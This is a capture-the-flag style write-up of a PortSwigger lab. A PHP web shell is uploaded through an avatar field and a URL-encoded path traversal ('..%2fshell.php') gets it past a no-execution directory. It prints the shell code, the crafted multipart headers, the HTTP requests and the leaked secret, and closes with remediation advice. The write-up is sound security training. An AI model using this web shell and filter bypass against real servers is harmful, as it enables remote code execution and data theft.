---
title: "PortSwigger Lab — Web Shell Upload via Path Traversal"
date: 2026-12-15
tags:
  - writeup
  - portswigger
  - file-upload
  - remote-code-execution
  - web-shell
  - path-traversal
draft: false
---

> [!summary] Executive Summary
> This lab's avatar upload feature applies **no restriction at all on file type** — a `shell.php` web shell uploads cleanly, just like in [[1 - File Upload - Remote Code Execution via Web Shell Upload|Lab 1]]. The twist is that the server is explicitly configured to **block script execution inside the `avatars/` directory**, so requesting the uploaded shell directly returns its PHP source as plain text rather than running it. The upload endpoint's `filename` field in the multipart request is, however, vulnerable to **path traversal**: a raw `../` sequence is stripped by the server, but **URL-encoding the forward slash** (`..%2f`) survives that filter and is decoded afterwards, placing the file one directory level up — in `/files/` itself, where execution is not blocked. Requesting the shell from its new parent-directory location executes it and leaks `/home/carlos/secret`.

## Reconnaissance & Enumeration

The lab description confirms the avatar upload function is vulnerable, but notes execution of user-supplied files is specifically prevented — implying a secondary vulnerability is needed to get around that restriction:

![[fileupload3-1-lab-overview.png]]

A legitimate JPEG avatar uploads normally, confirming the baseline upload flow:

![[fileupload3-2-legit-jpg-uploaded.png]]

```
The file avatars/cachemem.jpg has been uploaded.
```

Uploading `shell.php` directly (same filename convention used in the earlier File Upload labs) with the following payload:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

...is accepted without any file-type error, confirming there is no content or extension validation on this endpoint either:

![[fileupload3-3-shell-php-uploaded-no-filter.png]]

```
The file avatars/shell.php has been uploaded.
```

However, requesting the file directly at `/files/avatars/shell.php` does **not** execute it — the server returns the raw PHP source as plain text instead of running it:

![[fileupload3-4-shell-php-returned-as-plaintext.png]]

```http
GET /files/avatars/shell.php HTTP/2

HTTP/2 200 OK
...
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

This confirms the `avatars/` subdirectory has script execution explicitly disabled — a defense that, on its own, would have been sufficient to stop Lab 1's exact technique.

## Exploitation

The `POST /my-account/avatar` request was sent to Burp Repeater to manipulate the upload's `Content-Disposition` header directly. A first attempt adds a directory traversal sequence to the `filename` field to try to place the file one level above the restricted `avatars/` directory:

```
Content-Disposition: form-data; name="avatar"; filename="../shell.php"
```

The server strips the sequence — the upload confirmation message reveals the file still landed inside `avatars/`:

![[fileupload3-5-traversal-stripped.png]]

```
The file avatars/shell.php has been uploaded.
```

URL-encoding the forward slash in the traversal sequence (`../` → `..%2f`) bypasses this filter, since the filter only matches the literal `../` string and the encoded form is decoded by the server only **after** that check runs:

```
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
```

![[fileupload3-6-url-encoded-traversal-bypass.png]]

```
The file avatars/../shell.php has been uploaded.
```

This confirms the traversal sequence survived intact this time — the file was written one directory above `avatars/`, i.e. directly into `/files/`.

Burp's proxy history shows the browser's own automatic request for this filename returning a 404, since the browser's URL-encoding of the path differs from the raw value needed in the multipart body:

![[fileupload3-7-proxy-history-404.png]]

Switching back to Burp Repeater and requesting the file using the equivalent raw path confirms execution:

![[fileupload3-8-get-parent-dir-secret-leaked.png]]

```http
GET /files/avatars/../shell.php HTTP/2

HTTP/2 200 OK
...
MVtsXKiN7hZUXIQay8ONKAXX73hJxCJD
```

Since `/files/avatars/../shell.php` resolves to `/files/shell.php`, the file is now stored outside the directory with execution disabled and runs normally, returning carlos's secret.

The secret is submitted through the lab's "Submit solution" dialog:

![[fileupload3-9-submit-solution-dialog.png]]

Confirming the lab as solved:

![[fileupload3-10-lab-solved.png]]

## Privilege Escalation

Not applicable — as with the earlier labs in this series, achieving arbitrary PHP execution on the server is itself the full compromise; reading `carlos`'s secret is simply the lab's proof-of-impact mechanism.

## Remediation

- **Do not rely on a single directory-level execution restriction as the only control against malicious uploads.** Disabling script execution in the upload directory is a reasonable defense-in-depth layer, but it is not sufficient on its own if an attacker can still influence *where* the file is written.
- **Canonicalize and validate the uploaded filename server-side before using it in any filesystem path.** Stripping a literal `../` substring is not equivalent to path canonicalization — the filename must be fully URL-decoded first, and then re-validated (or, better, discarded entirely and replaced with a server-generated name) before it is ever used to build a file path.
- **Never derive a stored filename directly from client input.** Generating a random filename (or a hash) server-side and storing the original name only as metadata removes the entire path-traversal attack surface at the source.
- **Store uploaded files outside the web root entirely**, exactly as recommended in Lab 1 — this remains the most robust fix, since even a successful path traversal to a different directory would not result in code execution if no uploaded directory is served or executable at all.

## Lessons Learned

- This lab demonstrates that **defense-in-depth layers must each be independently robust** — the `avatars/` execution restriction was a real control, but it assumed the attacker's file would actually land inside `avatars/`. A separate, seemingly unrelated weakness (filename handling) undermined that assumption entirely.
- The specific bypass — a security filter checking for a literal string (`../`) before the input is fully decoded, while the underlying system uses the decoded value — is the exact same class of vulnerability as the **double-URL-encoding bypasses** seen in [[3 - SSRF - SSRF with Blacklist-Based Input Filter|SSRF Lab 3]] and [[5 - SSRF - SSRF with Whitelist-Based Input Filter|SSRF Lab 5]]: a validator and the component that actually consumes the data disagree on how many times to decode the input, and the attacker exploits that gap.
- Practically, whenever a path-traversal-style filter is suspected, testing with a single level of URL-encoding on the traversal sequence (`../` → `..%2f`, or on Windows-style separators) should be a standard, low-effort bypass attempt before assuming the filter is robust.
